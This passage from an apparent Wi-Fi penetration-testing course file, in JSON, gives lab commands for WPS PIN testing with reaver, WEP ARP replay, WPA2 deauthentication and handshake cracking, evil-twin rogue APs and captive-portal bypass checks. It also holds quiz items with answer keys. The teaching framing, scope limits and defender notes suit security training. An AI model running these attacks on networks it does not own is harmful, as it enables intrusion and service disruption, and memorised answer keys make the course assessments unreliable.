            "explanation": "A physical button does not establish the active WPS mode or lock policy."
          },
          "workedExample": "A WPS advertisement may be visible even when the router owner page shows WPS disabled; record both facts without claiming vulnerability.",
          "troubleshooting": "If wash reports no devices, check adapter driver support and monitor interface state. If the AP reports locked, do not defeat the lockout.",
          "cleanup": "Disable WPS after the exercise, return to managed mode and verify the test client reconnects."
        },
        {
          "id": "wps-pin-audit",
          "title": "Controlled WPS PIN validation",
          "theory": "A WPS PIN assessment tests whether a router's enrolment implementation permits unauthorised PIN-based enrolment. It can create repeated authentication traffic and may lock or disrupt the AP.",
          "deepDive": "Use a spare AP with no internet or production clients. Use its own BSSID and channel, set a short test window and stop when the router locks or the time limit expires. Modern APs may disable PIN enrolment or enforce lockout.",
          "workflow": "After confirming the owner AP has WPS PIN enabled and is isolated, run a short time-bounded test and inspect router event logs.",
          "commands": [
            {
              "command": "timeout 60s sudo reaver -i wlan1mon -b <LAB_BSSID> -c <LAB_CHANNEL> -vv",
              "environment": "Kali native terminal · sudo · isolated WPS lab AP",
              "purpose": "Run a maximum 60-second WPS PIN assessment against the owned AP.",
              "options": [
                "timeout 60s stops the process after one minute",
                "sudo provides radio access normally required for injection",
                "reaver is the WPS PIN assessment tool",
                "-i selects the monitor interface",
                "-b fixes the AP BSSID",
                "-c fixes the channel",
                "-vv increases diagnostic output"
              ],
              "expected": "Reaver reports association and WPS state; a short run may end before a result. Router lockout is a valid finding.",
              "boundary": "Use only the spare AP you own, its exact BSSID/channel and the dedicated adapter. Keep the 60-second limit."
            }
          ],
          "practice": "Record start/stop time, AP logs, WPS lock state, firmware, tool version, whether PIN enrolment was enabled and stopping condition.",
          "defender": "Monitor bursts of WPS registrar traffic, repeated PIN attempts and WPS lock events. Disable WPS PIN where unnecessary.",
          "quiz": {
            "question": "What is the correct response when the AP enters WPS lockout?",
            "choices": [
              "Ignore the lockout",
              "Stop, preserve evidence and verify the defensive lockout",
              "Switch to nearby APs",
              "Continue indefinitely"
            ],
            "correct": 1,
            "explanation": "Lockout is a security control and must be respected."
          },
          "workedExample": "An inconclusive one-minute test proves only the observed lock behaviour in that time window; it does not prove that every WPS implementation is secure.",
          "troubleshooting": "If association fails, confirm WPS PIN is enabled on the owner AP and that the correct BSSID/channel is used.",
          "cleanup": "Stop Reaver, confirm it is no longer running, disable WPS on the router and verify the baseline."
        }
      ],
      "assessment": {
        "question": "What makes this WPS assessment result reproducible?",
        "choices": [
          "A screenshot without context",
          "Recorded AP identity, channel, adapter, tool version, exact command and outcome",
          "A guess based on signal strength",
          "A scan of every visible network"
        ],
        "correct": 1,
        "explanation": "A reproducible assessment records target identity, environment, parameters, evidence and limits."
      },
      "deliverable": "Controlled WPS PIN review on the spare AP with documented lockout and time limit."
    },
    {
      "id": "wifi-wep-attacks",
      "path": "pentest",
      "title": "Wired Equivalent Privacy (WEP) Attacks",
      "level": "Medium",
      "duration": "5–8 h",
      "summary": "Understand WEP's RC4/IV design, fake authentication, ARP replay, IV collection and offline key recovery using a spare legacy router and test client.",
      "prerequisites": [
        "wireless-assessment",
        "networking-foundations"
      ],
      "tools": [
        "Aircrack-ng",
        "Airodump-ng",
        "Aireplay-ng",
        "Wireshark"
      ],
      "sections": [
        {
          "id": "wep-weakness",
          "title": "Why WEP is cryptographically broken",
          "theory": "WEP combines RC4 with a short initialization vector and weak integrity protection. IV reuse and statistical weaknesses make captured traffic useful for recovering the WEP key. It is obsolete and should never protect a real network.",
          "deepDive": "Learn open-system and shared-key authentication, IV reuse, ARP packet replay and why stream-cipher keystream reuse exposes plaintext relationships. WEP is different from WPA/WPA2: fake authentication and ARP replay are WEP-specific.",
          "workflow": "Use a spare legacy router configured only for WEP, a dedicated test client and a monitor adapter. Confirm the lab SSID and BSSID in the router owner panel.",
          "commands": [
            {
              "command": "sudo airodump-ng --bssid <LAB_BSSID> --channel <LAB_CHANNEL> --write ./wifi-lab/wep-capture wlan1mon",
              "environment": "Kali native terminal · sudo · dedicated monitor adapter",
              "purpose": "Capture only frames from the owned WEP lab AP.",
              "options": [
                "--bssid restricts capture to one AP radio",
                "--channel fixes the channel",
                "--write sets a new output-file prefix",
                "wlan1mon is the selected monitor interface"
              ],
              "expected": "Airodump-ng shows the AP and packet/IV counters; capture files appear under ./wifi-lab.",
              "boundary": "The BSSID and channel must belong to your own legacy AP. Stop if unrelated clients appear."
            },
            {
              "command": "sudo aireplay-ng --test -a <LAB_BSSID> wlan1mon",
              "environment": "Kali native terminal · sudo · monitor adapter",
              "purpose": "Check whether the adapter can inject frames to the selected lab AP.",
              "options": [
                "--test runs the injection test",
                "-a selects the AP BSSID",
                "wlan1mon is the monitor interface"
              ],
              "expected": "A result indicating injection success or failure; chipset and driver support differ.",
              "boundary": "Test against the owned AP only. Injection capability is not permission to transmit elsewhere."
            }
          ],
          "practice": "Explain how IV reuse enables WEP key recovery. Record adapter/driver, channel, IV count, capture hash and AP identity.",
          "defender": "Inventory and remove legacy WEP; alert when an AP advertises obsolete privacy settings.",
          "quiz": {
            "question": "Which weakness is central to classic WEP key recovery?",
            "choices": [
              "Long SSIDs",
              "Short/reused IVs and weak protocol construction",
              "PMF",
              "TLS certificates"
            ],
            "correct": 1,
            "explanation": "WEP's IV and RC4 construction allow statistical key recovery."
          },
          "workedExample": "An AP advertising WEP is a configuration finding before any key recovery is attempted.",
          "troubleshooting": "If no AP appears, check the channel and monitor interface. If injection fails, verify chipset/driver support rather than forcing driver changes.",
          "cleanup": "Stop capture, hash the PCAP and power down the WEP AP after the lesson."
        },
        {
          "id": "wep-replay",
          "title": "Fake authentication, ARP replay and offline recovery",
          "theory": "WEP fake authentication establishes a station identity for specific replay workflows. ARP replay retransmits a captured ARP request so the AP emits additional encrypted frames with new IVs. The collected IVs can then be analysed offline.",
          "deepDive": "`aireplay-ng --fakeauth` is attack mode 1 and `--arpreplay` is mode 3. These do not apply to WPA2/WPA3. Offline recovery is performed against the saved capture, not by transmitting password guesses to the AP.",
          "workflow": "Run fake authentication and ARP replay only after confirming the AP is WEP-only and the test adapter belongs to your lab.",
          "commands": [
            {
              "command": "sudo aireplay-ng --fakeauth 0 -e CQ-WEP-LAB -a <LAB_BSSID> -h <TEST_ADAPTER_MAC> wlan1mon",
              "environment": "Kali native terminal · sudo · isolated WEP AP",
              "purpose": "Perform WEP fake authentication with your lab adapter identity.",
              "options": [
                "--fakeauth 0 selects fake authentication with zero-second reassociation delay",
                "-e supplies the lab SSID",
                "-a selects your AP BSSID",
                "-h supplies the authorised lab adapter MAC",
                "wlan1mon is the monitor interface"
              ],
              "expected": "Aireplay-ng reports authentication/association status; compatibility depends on the AP and adapter.",
              "boundary": "Only the spare WEP AP and your own adapter. This mode is specific to WEP and must not be pointed at WPA networks."
            },
            {
              "command": "sudo aireplay-ng --arpreplay -b <LAB_BSSID> -h <TEST_CLIENT_MAC> wlan1mon",
              "environment": "Kali native terminal · sudo · isolated WEP lab",
              "purpose": "Replay ARP requests for the single WEP AP using the lab client address.",
              "options": [
                "--arpreplay selects ARP-request replay",
                "-b selects the WEP AP BSSID",
                "-h supplies the authorised station MAC",
                "wlan1mon is the monitor interface"
              ],
              "expected": "Aireplay-ng reports whether an ARP request was found and replayed; Airodump's IV counter may rise.",
              "boundary": "Use only the owned WEP AP and test client. Stop after a short observation window."
            }
          ],
          "practice": "Submit the sequence (capture → fake authentication/ARP replay → IV accumulation → offline analysis), capture hash, IV count and result limitations.",
          "defender": "Explain why WPA2/WPA3 do not use this WEP ARP-replay workflow and why obsolete WEP must be disabled.",
          "quiz": {
            "question": "Does WEP ARP replay apply to WPA2?",
            "choices": [
              "Yes, it is identical",
              "No; it is a WEP-specific traffic-generation technique",
              "Only on 5 GHz",
              "Only with WPA3"
            ],
            "correct": 1,
            "explanation": "The technique exploits WEP's IV design."
          },
          "workedExample": "An offline 'not enough IVs' result means the capture lacks suitable traffic; it does not establish that another protocol is weak.",
          "troubleshooting": "Stop aireplay-ng, stop airodump-ng, return to managed mode and retain only approved lab evidence.",
          "cleanup": "Fake authentication, limited ARP replay and offline WEP analysis on a spare owned AP."
        }
      ],
      "assessment": {
        "question": "What makes this wireless assessment result reproducible?",
        "choices": [
          "A screenshot without context",
          "Recorded AP/client identifiers, channel, adapter, command, output and limitations",
          "A scan of every visible network",
          "A guess based on signal strength"
        ],
        "correct": 1,
        "explanation": "Reproducibility depends on recorded target identity, method and evidence."
      }
    },
    {
      "id": "wifi-wpa-wpa2-attacks",
      "path": "pentest",
      "title": "Attacking WPA/WPA2-Personal Wi-Fi",
      "level": "Medium",
      "duration": "5–8 h",
      "summary": "Capture the four-way handshake or PMKID from your own WPA2 lab AP, understand offline passphrase auditing and test management-frame protections.",
      "prerequisites": [
        "wireless-assessment",
        "networking-foundations"
      ],
      "tools": [
        "Aircrack-ng",
        "Airodump-ng",
        "Aireplay-ng",
        "Wireshark",
        "Hashcat"
      ],
      "sections": [
        {
          "id": "wpa-handshake",
          "title": "WPA/WPA2 authentication and the four-way handshake",
          "theory": "WPA2-Personal derives key material from the passphrase and SSID. The four-way handshake confirms that client and AP possess the derived key material and establishes fresh session keys. The passphrase is not sent in plaintext over the air.",
          "deepDive": "A capture needs a complete usable handshake from the target AP. PMKID-based approaches target a different exchange. The SSID is part of the derivation, so the capture and correct network identity matter. Protected Management Frames reduce spoofed deauthentication/disassociation risk when negotiated and enforced.",
          "workflow": "Identify your owned AP and dedicated client, then passively capture the AP's channel while the test client reconnects normally.",
          "commands": [
            {
              "command": "sudo airodump-ng --bssid <LAB_BSSID> --channel <LAB_CHANNEL> --write ./wifi-lab/wpa2-lab wlan1mon",
              "environment": "Kali native terminal · sudo · dedicated monitor adapter",
              "purpose": "Capture only the assigned WPA2 AP while the test client associates.",
              "options": [
                "--bssid limits the AP filter",
                "--channel pins the adapter to the AP channel",
                "--write chooses a new capture prefix",
                "wlan1mon is the monitor interface"
              ],
              "expected": "Airodump-ng shows the AP and connected test client; a handshake indicator appears when a complete handshake is captured.",
              "boundary": "Only the owned AP BSSID and dedicated test client. Do not collect other APs."
            },
            {
              "command": "tshark -r ./wifi-lab/wpa2-lab-01.cap -Y eapol -T fields -e frame.number -e wlan.sa -e wlan.da",
              "environment": "Kali native terminal · normal user · offline capture",
              "purpose": "List EAPOL frames in the saved capture for handshake inspection.",
              "options": [
                "-r reads the saved capture",
                "-Y eapol filters EAPOL frames",
                "-T fields selects field output",
                "-e chooses packet number, source and destination fields"
              ],
              "expected": "Rows of EAPOL frames if the file contains the handshake; no rows if none were captured.",
              "boundary": "Analyse only the saved lab capture; preserve the original file."
            }
          ],
          "practice": "Identify the four EAPOL message roles where available, AP/client addresses and capture time. Explain why the frames are not the plaintext PSK.",
          "defender": "Detect repeated handshakes, abnormal association churn, deauthentication frames and weak PSK configuration. Enforce PMF where supported.",
          "quiz": {
            "question": "What does a captured WPA2 four-way handshake provide to an auditor?",
            "choices": [
              "The plaintext passphrase",
              "Material that can be checked offline against candidate passphrases",
              "The router administrator password",
              "A guarantee the AP is vulnerable"
            ],
            "correct": 1,
            "explanation": "The handshake permits offline candidate verification but does not reveal the passphrase directly."
          },
          "workedExample": "A packet list with EAPOL frames shows protocol activity; confirm a complete valid handshake before an offline audit.",
          "troubleshooting": "If no handshake is shown, wait for the test client to reconnect naturally, verify channel/BSSID and confirm the interface is in monitor mode.",
          "cleanup": "Stop capture after the lab handshake, hash the PCAP and move to offline analysis."
        },
        {
          "id": "wpa-deauth-offline",
          "title": "Targeted deauthentication and offline PSK audit",
          "theory": "Deauthentication frames can force a client to reassociate; capturing the resulting handshake is a classic WPA/WPA2 assessment technique. Unprotected management frames allow spoofing; PMF helps protect robust management exchanges.",
          "deepDive": "Use a very small count and a client MAC belonging to your own test device. Targeting all clients can disconnect everyone on the AP. WPA3 and PMF may block or ignore spoofed deauthentication frames.",
          "workflow": "First attempt natural reconnect. Only when testing deauthentication protection on the isolated lab AP, send three frames to the dedicated test client and stop.",
          "commands": [
            {
              "command": "sudo aireplay-ng -0 3 -a <LAB_BSSID> -c <TEST_CLIENT_MAC> wlan1mon",
              "environment": "Kali native terminal · sudo · isolated AP and one test client",
              "purpose": "Send exactly three deauthentication frames to your own test client, not every station.",
              "options": [
                "-0 selects deauthentication mode",
                "3 caps the number of frames",
                "-a selects the AP BSSID",
                "-c restricts the target to one test-client MAC",
                "wlan1mon is the monitor interface"
              ],
              "expected": "Aireplay-ng may report frames sent; the client may reconnect or ignore them if PMF is active.",
              "boundary": "Use only your own isolated AP and test client. Never omit -c in this lesson; do not use continuous deauthentication."
            },
            {
              "command": "aircrack-ng -b <LAB_BSSID> -w ./wifi-lab/lab-candidates.txt ./wifi-lab/wpa2-lab-01.cap",
              "environment": "Kali native terminal · normal user · offline",
              "purpose": "Test a small synthetic candidate list against the captured lab handshake.",
              "options": [
                "-b selects the AP BSSID",
                "-w points to the chosen candidate file",
                "the capture is the final argument",
                "This is offline analysis; it does not transmit guesses to the AP"
              ],
              "expected": "Aircrack-ng reports a key only if the synthetic lab passphrase appears in the chosen list; otherwise no match is found.",
              "boundary": "Use only the capture from your AP and a generated lab-only candidate list."
            }
          ],
          "practice": "Compare natural reconnect and bounded deauthentication. Record client behaviour, PMF setting, EAPOL evidence, candidate-list hash and offline audit result.",
          "defender": "Recommend a long random PSK, WPA3, PMF required where possible, firmware updates and wireless IDS monitoring.",
          "quiz": {
            "question": "What does a failed offline dictionary test prove?",
            "choices": [
              "The PSK cannot be recovered",
              "Only that tested candidates did not match the captured exchange",
              "The capture is always WPA3",
              "PMF is disabled"
            ],
            "correct": 1,
            "explanation": "Results are limited to capture validity and candidate coverage."
          },
          "workedExample": "A successful synthetic match proves the chosen passphrase was present in the supplied list; it is not a reason to test anyone else's passwords.",
          "troubleshooting": "If injection fails, check driver support and PMF configuration; if offline testing fails, verify capture completeness, BSSID and wordlist format.",
          "cleanup": "Stop aireplay-ng/airodump-ng, return to managed mode, delete temporary candidate lists and rotate the lab PSK."
        }
      ],
      "assessment": {
        "question": "What makes this wireless assessment result reproducible?",
        "choices": [
          "A screenshot without context",
          "Recorded AP/client identifiers, channel, adapter, command, output and limitations",
          "A scan of every visible network",
          "A guess based on signal strength"
        ],
        "correct": 1,
        "explanation": "Reproducibility depends on recorded target identity, method and evidence."
      }
    },
    {
      "id": "wifi-evil-twin-attacks",
      "path": "pentest",
      "title": "Wi-Fi Evil Twin, Rogue AP and Deauthentication Attacks",
      "level": "Medium",
      "duration": "6–10 h",
      "summary": "Build a second access point you own with the same unique lab SSID, test client roaming, practise bounded deauthentication and study captive-portal/MITM indicators.",
      "prerequisites": [
        "wireless-assessment",
        "wifi-wpa-wpa2-attacks"
      ],
      "tools": [
        "hostapd",
        "dnsmasq",
        "Aircrack-ng",
        "Kismet",
        "Wireshark",
        "Bettercap"
      ],
      "sections": [
        {
          "id": "evil-twin-setup",
          "title": "Duplicate SSID and rogue AP mechanics",
          "theory": "An evil twin is a rogue access point advertising the same SSID as a legitimate AP. A client may choose the rogue radio because of signal strength, saved network policy, security-mode compatibility or user selection. SSID equality does not establish that the AP is trusted.",
          "deepDive": "A rogue AP may imitate an open, WPA2, WPA3 or Enterprise network. An open impostor does not automatically decrypt WPA2 traffic. The threat depends on client behaviour, portal trust, certificate validation, network routing and whether the user submits sensitive information.",
          "workflow": "Create a second AP using a dedicated adapter. Set both APs to the unique CQ-LAB-ONLY SSID, disable upstream internet and place only your test client in the room.",
          "commands": [
            {
              "command": "sudo hostapd ./labs/wireless/configs/evil-twin-open.conf",
              "environment": "Kali lab host · sudo · dedicated AP-mode adapter",
              "purpose": "Start the open secondary AP using the isolated lab configuration.",
              "options": [
                "sudo requests radio configuration privileges",
                "hostapd manages an IEEE 802.11 access point",
                "the configuration defines interface, SSID, channel and security"
              ],
              "expected": "hostapd reports that the interface is enabled and beacons are being transmitted.",
              "boundary": "Use the spare AP-mode adapter and CQ-LAB-ONLY SSID. Do not connect it to a bridge or internet uplink."
            },
            {
              "command": "nmcli -f SSID,BSSID,CHAN,SECURITY,SIGNAL dev wifi list",
              "environment": "Kali native terminal · normal user",
              "purpose": "Observe both AP advertisements and compare identity/security parameters.",
              "options": [
                "-f selects display fields",
                "SSID is the network name",
                "BSSID identifies each radio",
                "CHAN and SECURITY show channel and advertised protection",
                "SIGNAL is received signal strength"
              ],
              "expected": "Two entries may show the same CQ-LAB-ONLY SSID but different BSSIDs/security modes.",
              "boundary": "Do not record unrelated nearby SSIDs/BSSIDs. Keep the exercise constrained to the lab SSID."
            }
          ],
          "practice": "Create a topology diagram and record both AP BSSIDs, channel, security mode, signal strength, DHCP/DNS path and client association decision.",
          "defender": "Rogue AP detection compares known SSID/BSSID/channel/security inventories, controller association records and unexpected DHCP/DNS paths.",
          "quiz": {
            "question": "What identifies two radios advertising the same SSID?",
            "choices": [
              "SSID alone",
              "BSSID plus security and channel context",
              "Browser homepage",
              "User password"
            ],
            "correct": 1,
            "explanation": "Different radios can advertise the same SSID; BSSID distinguishes them."
          },
          "workedExample": "Two entries with matching SSIDs and distinct BSSIDs prove duplicate advertisement, not yet that a client will connect to the rogue AP.",
          "troubleshooting": "If hostapd fails, verify adapter AP-mode support and regulatory channel availability. Do not bypass regulatory controls.",
          "cleanup": "Stop hostapd with Ctrl+C, power down the rogue AP and confirm the client reconnects to the primary AP."
        },
        {
          "id": "evil-twin-deauth-portal",
          "title": "Targeted deauthentication and synthetic captive portal",
          "theory": "A rogue AP operator may use signal attraction (enticement) or management-frame disruption (coercion) to influence client roaming. After association, a captive portal may present a fake sign-in page or manipulate DNS/HTTP. TLS and correctly validated EAP server certificates limit credential exposure.",
          "deepDive": "A WPA2 PSK network cannot be impersonated simply by copying its SSID. Enterprise evil twins often exploit weak certificate validation or users accepting prompts. This exercise uses a captive portal that accepts only a known synthetic marker and records only the result, never submitted credential text.",
          "workflow": "First test natural roaming. Then, on the isolated AP only, send a tiny targeted deauthentication burst to your own test client, observe reassociation, and submit the fake training marker to the local portal.",
          "commands": [
            {
              "command": "sudo aireplay-ng -0 3 -a <PRIMARY_LAB_BSSID> -c <TEST_CLIENT_MAC> wlan1mon",
              "environment": "Kali native terminal · sudo · isolated wireless lab",
              "purpose": "Send three deauthentication frames to your own test client.",
              "options": [
                "-0 selects deauthentication mode",
                "3 caps the operation at three frames",
                "-a selects the primary owned AP BSSID",
                "-c restricts the target to one test-client MAC",
                "wlan1mon is the monitor interface"
              ],
              "expected": "Aireplay-ng may report frames sent; the client may reconnect or ignore them if PMF is active.",
              "boundary": "Use only the BSSID of your own AP and your own test-client MAC. Never omit -c; do not use continuous deauthentication."
            },
            {
              "command": "python3 labs/wireless/portal.py --bind 192.168.77.1 --port 8080",
              "environment": "Kali lab host · sudo · isolated AP subnet",
              "purpose": "Start the synthetic captive portal on the dedicated lab AP address.",
              "options": [
                "python3 runs the standard-library HTTP server",
                "portal.py is the local synthetic portal",
                "--bind selects the private AP interface address",
                "--port 8080 uses an unprivileged HTTP port"
              ],
              "expected": "The server reports that it is listening on 192.168.77.1:8080; the test client can open http://portal.test:8080/ when lab DNS is running.",
              "boundary": "Run only on the isolated 192.168.77.0/24 AP subnet. The form accepts demo-only data and never stores submitted secret text."
            }
          ],
          "practice": "Record the client trust decision, AP BSSID, deauth frame count, PMF behaviour, portal redirect, cookie flags, DNS response and synthetic result.",
          "defender": "Monitor deauthentication/disassociation bursts, duplicate SSIDs, rogue DHCP/DNS, unexpected portal redirects and invalid EAP server certificates.",
          "quiz": {
            "question": "Which control most directly mitigates enterprise credential exposure to a rogue EAP server?",
            "choices": [
              "Matching SSID only",
              "Strict server-certificate validation in the client supplicant",
              "Higher AP power",
              "Hiding the SSID"
            ],
            "correct": 1,
            "explanation": "The client must validate the expected authentication server identity."
          },
          "workedExample": "Test marker: enter `training-user` and `demo-only`. The server logs only accepted/rejected status, timestamp and client IP; it does not log the entered values.",
          "troubleshooting": "If the client stays on the primary AP, inspect saved-profile policy and signal levels; do not exceed regulatory power limits. If the portal does not load, inspect the isolated DHCP/DNS setup.",
          "cleanup": "Stop the portal, DNS/DHCP and AP; delete portal cookies, remove temporary client profiles and confirm the primary AP is restored."
        }
      ],
      "assessment": {
        "question": "Which evidence best demonstrates an evil-twin test?",
        "choices": [
          "The rogue AP has a strong signal",
          "The client association and BSSID/security change are observed and documented",
          "The SSID text matches",
          "The router has internet access"
        ],
        "correct": 1,
        "explanation": "The client association decision and AP identity changes establish the test outcome."
      },
      "deliverable": "Evil-twin report with two AP identities, one test client, bounded deauthentication and synthetic portal evidence."
    },
    {
      "id": "wifi-wpa3-attacks",
      "path": "pentest",
      "title": "Attacking WPA3, OWE and Enterprise Wi-Fi",
      "level": "Medium",
      "duration": "5–8 h",
      "summary": "Assess SAE, OWE, transition-mode downgrade exposure, PMF, WPA3-Enterprise and EAP-PWD using your own AP and synthetic client profiles.",
      "prerequisites": [
        "wifi-wpa-wpa2-attacks"
      ],
      "tools": [
        "Wireshark",
        "TShark",
        "hostapd",
        "wpa_supplicant",
        "hcxtools",
        "Kismet"
      ],
      "sections": [
        {
          "id": "wpa3-auth-model",
          "title": "SAE, OWE and EAP-PWD",
          "theory": "WPA3-Personal replaces the WPA2 PSK handshake design with Simultaneous Authentication of Equals (SAE), a password-authenticated key exchange designed to resist passive offline dictionary attacks. Opportunistic Wireless Encryption (OWE) provides encryption for open networks without authenticating the user. WPA3-Enterprise uses 802.1X/EAP.",
          "deepDive": "SAE changes how password-derived key material is established; it does not make weak passwords, client mistakes, firmware vulnerabilities or online guessing impossible. OWE encrypts the radio link but does not prove that an AP is trustworthy. Enterprise EAP depends on server and, for some methods, client certificate validation.",
          "workflow": "Compare the owner AP's WPA3-only and transition-mode settings. Connect only your test client and record the negotiated protocol, AP identity and PMF state.",
          "commands": [
            {
              "command": "nmcli -f SSID,BSSID,CHAN,SECURITY,SIGNAL dev wifi list",
              "environment": "Kali native terminal · normal user",
              "purpose": "Observe the lab AP's advertised security and channel.",
              "options": [
                "nmcli invokes NetworkManager",
                "-f selects the displayed fields",
                "SSID/BSSID identify network name and radio",
                "CHAN/SECURITY/SIGNAL show channel, mode and strength"
              ],
              "expected": "A row for the owned AP; transition mode may advertise more than one compatible security mode.",
              "boundary": "Record only the lab SSID and BSSID."
            },
            {
              "command": "iw dev <MANAGED_INTERFACE> link",
              "environment": "Kali native terminal · normal user",
              "purpose": "Check which AP the test adapter is associated with.",
              "options": [
                "iw is the nl80211 wireless utility",
                "dev selects the interface",
                "link prints current association details"
              ],
              "expected": "Connected BSSID, SSID and signal, or a Not connected result.",
              "boundary": "Use the dedicated test adapter and redact identifiers before sharing."
            }
          ],
          "practice": "Compare WPA2, WPA3-SAE and OWE behaviour; record AP firmware, transition mode, negotiated protocol and client profile.",
          "defender": "Require modern WPA3 where compatible, disable unsafe transition settings when possible and maintain client certificate validation for Enterprise EAP.",
          "quiz": {
            "question": "Does OWE authenticate the access point?",
            "choices": [
              "Yes, it proves the AP is legitimate",
              "No; it encrypts an open link but does not authenticate the AP",
              "It is the same as EAP-TLS",
              "It disables encryption"
            ],
            "correct": 1,
            "explanation": "OWE protects link confidentiality without proving the AP identity."
          },
          "workedExample": "An OWE connection may be encrypted while still being connected to an impostor AP. Validate AP identity and application TLS separately.",
          "troubleshooting": "If the client falls back to WPA2, inspect transition-mode settings and saved profiles. If WPA3 is unavailable, verify hardware and driver support.",
          "cleanup": "Restore the router's approved security mode, remove temporary profiles and verify the client reconnects."
        },
        {
          "id": "wpa3-transition-pmf",
          "title": "Transition mode, PMF and implementation testing",
          "theory": "WPA3 deployments require Protected Management Frames (PMF) for certified operation, but transition networks, client interoperability and implementation flaws can create downgrade or denial-of-service exposure.",
          "deepDive": "Study OWE evil twins, SAE downgrade and online-guessing risks, transition-mode evil twins, DoS resilience and WPA3-Enterprise review. Assess only your owned AP/client pair, and distinguish protocol behaviour from an implementation vulnerability.",
          "workflow": "Capture the lab AP's beacons and compare security information elements with the AP owner configuration. Verify PMF capability and whether it is optional or required.",
          "commands": [
            {
              "command": "sudo tshark -i <MONITOR_INTERFACE> -Y 'wlan.fc.type_subtype==8' -c 25 -V",
              "environment": "Kali native terminal · sudo · monitor adapter",
              "purpose": "Inspect up to 25 beacon frames from the lab channel.",
              "options": [
                "-i selects the capture interface",
                "-Y filters beacon frames",
                "-c 25 limits the capture count",
                "-V prints protocol details including RSN information"
              ],
              "expected": "Decoded beacon details include RSN and management-frame information where exposed by the adapter.",
              "boundary": "Set the adapter to your AP's channel and inspect only your lab AP."
            },
            {
              "command": "tshark -r ./wifi-lab/wpa3-lab.pcapng -Y 'wlan.fc.type_subtype==8' -T fields -e wlan.bssid -e wlan.ssid",
              "environment": "Kali native terminal · normal user · offline capture",
              "purpose": "Extract AP identity and network name from the saved lab capture.",
              "options": [
                "-r reads the saved capture",
                "-Y selects beacon frames",
                "-T fields selects compact output",
                "-e chooses BSSID and SSID fields"
              ],
              "expected": "Rows identifying the lab AP if the saved capture contains beacon frames.",
              "boundary": "Use only your own AP capture."
            }
          ],
          "practice": "Create a table of security mode, negotiated protocol, PMF required/capable, client fallback behaviour and firmware version.",
          "defender": "Monitor transition-mode use, unusual association changes and missing PMF requirements. Apply firmware updates and client supplicant policy.",
          "quiz": {
            "question": "What is the strongest PMF policy for a modern WPA3-only lab?",
            "choices": [
              "Disabled",
              "Optional on every client",
              "Required, where supported and compatible",
              "Replace it with a hidden SSID"
            ],
            "correct": 2,
            "explanation": "PMF-required protects robust management frames and is part of WPA3-certified operation."
          },
          "workedExample": "Beacon evidence and owner configuration together establish PMF capability/requirement; a UI label alone may be insufficient.",
          "troubleshooting": "If no beacon is visible, confirm channel, adapter mode and capture permissions. Do not remove regulatory restrictions.",
          "cleanup": "Stop capture, return the monitor adapter to managed mode and restore the approved AP configuration."
        }
      ],
      "assessment": {
        "question": "Which evidence makes this assessment defensible?",
        "choices": [
          "Only the final tool banner",
          "Exact requests, environment, scope, result and remediation/retest evidence",
          "The strongest signal",
          "A guess based on product name"
        ],
        "correct": 1,
        "explanation": "Evidence must show what was tested, where, how and what the result means."
      },
      "deliverable": "WPA3/OWE/Enterprise assessment report with transition-mode and PMF evidence."
    },
    {
      "id": "wifi-captive-portals",
      "path": "pentest",
      "title": "Captive Portal Architecture, Bypass Testing and Session Security",
      "level": "Medium",
      "duration": "5–8 h",
      "summary": "Understand captive-portal detection, DNS/DHCP/HTTP flows, session enforcement, weak client identity and safe bypass validation in the local synthetic portal.",
      "prerequisites": [
        "wifi-evil-twin-attacks",
        "web-auth-access"
      ],
      "tools": [
        "curl",
        "dnsmasq",
        "Wireshark",
        "TShark",
        "Python",
        "Burp Suite"
      ],
      "sections": [
        {
          "id": "portal-protocol-flow",
          "title": "Captive portal traffic flow and trust boundaries",
          "theory": "A captive portal gates network access after a client joins Wi-Fi. The client receives an address and route using DHCP, resolves names using DNS and is redirected or prompted before broader access. Portal enforcement may live on a gateway, controller, firewall or identity service.",
          "deepDive": "Captive-portal detection can use HTTP probes and DNS behaviour. HTTPS should not be transparently intercepted by substituting certificates. MAC-address-only admission is weak because clients randomise addresses and an attacker can change them. Session tokens, expiry, logout and server-side authorization matter.",
          "workflow": "Start the CyberQuest synthetic portal on the isolated wireless subnet. Inspect the landing page, health route, response headers, DNS resolution and DHCP lease.",
          "commands": [
            {
              "command": "curl -i http://portal.test:8080/",
              "environment": "Kali test client → isolated portal",
              "purpose": "Inspect the landing page and response headers.",
              "options": [
                "curl sends an HTTP request",
                "-i includes status and response headers",
                "portal.test resolves to the isolated portal address through lab DNS",
                "8080 is the local training service port"
              ],
              "expected": "HTTP 200 and the synthetic-only training form; headers include no-store and security controls.",
              "boundary": "Use the isolated lab DNS and synthetic portal only."
            },
            {
              "command": "dig portal.test @192.168.77.1",
              "environment": "Kali test client → lab DNS server",
              "purpose": "Check that the lab DNS service resolves the portal hostname.",
              "options": [
                "dig is a DNS query tool",
                "portal.test is the lab name",
                "@192.168.77.1 selects the lab DNS server"
              ],
              "expected": "The answer points to 192.168.77.1 while the rogue AP lab is running.",
              "boundary": "Do not replace DNS with an unapproved network."
            }
          ],
          "practice": "Draw DHCP, DNS, gateway, redirect, portal, cookie and protected-resource flows. Record each HTTP status and cookie flag.",
          "defender": "Monitor DHCP/DNS changes, portal redirects, DNS anomalies, unexpected access before authentication and session anomalies.",
          "quiz": {
            "question": "Why is a MAC address insufficient as a strong portal identity?",
            "choices": [
              "It is encrypted",
              "It can be randomised or changed and does not authenticate a person",
              "It is a password hash",
              "It never appears on Wi-Fi"
            ],
            "correct": 1,
            "explanation": "MAC addresses identify an interface at layer 2, not a trusted user identity."
          },
          "workedExample": "An HTTP redirect is visible in response status and Location headers; it does not demonstrate that the portal enforces authorization on every protected route.",
          "troubleshooting": "If the name does not resolve, inspect the test client's DNS lease and dnsmasq log. If the page fails, test the health route by IP.",
          "cleanup": "Stop DNS and portal services and delete the temporary client profile and cookies."
        },
        {
          "id": "portal-bypass-and-sessions",
          "title": "Session enforcement and captive-portal bypass validation",
          "theory": "A captive portal is bypassed when a client reaches a protected resource without completing the required authorization step. Common weaknesses include trusting MAC allow-lists, exposing backend routes, weak session identifiers, missing expiry/logout, trusting client headers and enforcing authorization only in the browser.",
          "deepDive": "Use the synthetic CyberQuest portal's protected route. Test unauthenticated access, submit only the fixed training marker, inspect Set-Cookie attributes, access the protected resource with and without the cookie, and test logout. This demonstrates session enforcement without capturing real credentials.",
          "workflow": "Compare requests before login, after accepted synthetic login, after cookie removal and after logout. Treat status codes and server state as evidence.",
          "commands": [
            {
              "command": "curl -i http://portal.test:8080/protected",
              "environment": "Kali test client → isolated portal",
              "purpose": "Request the protected resource without a session cookie.",
              "options": [
                "curl sends an HTTP GET",
                "-i includes response headers",
                "No cookie jar is supplied"
